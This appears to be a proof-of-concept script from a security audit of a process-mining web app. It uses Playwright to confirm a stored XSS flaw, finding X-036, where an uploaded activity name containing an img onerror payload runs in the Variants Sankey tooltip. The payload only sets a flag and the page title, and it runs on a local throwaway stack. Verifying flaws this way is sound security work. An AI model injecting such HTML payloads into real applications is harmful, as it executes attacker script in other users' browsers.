// X-036 proof: an activity name runs as HTML in the Variants Sankey tooltip.
//
// Setup (a throwaway stack, never a shared one): upload a log whose activity is
//   <img src=x onerror="window.__xss=(window.__xss||0)+1;document.title='XSS-FIRED'">
// map its columns, then run this with a token that can open the log:
//
//   FM_BASE=http://localhost:3300 FM_TOKEN=<jwt> FM_LOG_ID=<event log id> node x036_sankey_tooltip_xss.mjs
//
// On a DEMO_MODE stack leave FM_TOKEN empty: the SPA logs in as the demo user.
// Needs `npm i playwright && npx playwright install chromium` in a scratch dir.
import { chromium } from 'playwright';

const base = process.env.FM_BASE || 'http://localhost:3300';
const token = process.env.FM_TOKEN || '';
const logId = process.env.FM_LOG_ID;

const browser = await chromium.launch();
const page = await browser.newPage({ viewport: { width: 1400, height: 900 } });
await page.goto(`${base}/login?tours=off`);
await page.evaluate((t) => {
  if (t) localStorage.setItem('flowminer_token', t);
  localStorage.setItem('flowminer-tour-done::variants', '1');
}, token);
await page.goto(`${base}/variants/${logId}?tours=off`);
await page.waitForTimeout(4000);
await page.getByRole('button', { name: /^Flow$/ }).first().click();
await page.waitForTimeout(3000);

// Sweep the pointer over the Sankey until a link tooltip opens.
let fired = false;
for (const canvas of await page.locator('canvas').all()) {
  const box = await canvas.boundingBox();
  if (!box || box.width < 200) continue;
  for (let y = 1; y < 25 && !fired; y++) {
    for (let x = 1; x < 40 && !fired; x++) {
      await page.mouse.move(box.x + (box.width * x) / 40, box.y + (box.height * y) / 25);
      await page.waitForTimeout(15);
      fired = await page.evaluate(() => Boolean(window.__xss));
    }
  }
  if (fired) break;
}
console.log('onerror ran:', fired, '| title:', await page.title());
await page.screenshot({ path: process.env.FM_SHOT || 'x036-sankey-tooltip-xss.png' });
await browser.close();
process.exit(fired ? 1 : 0);
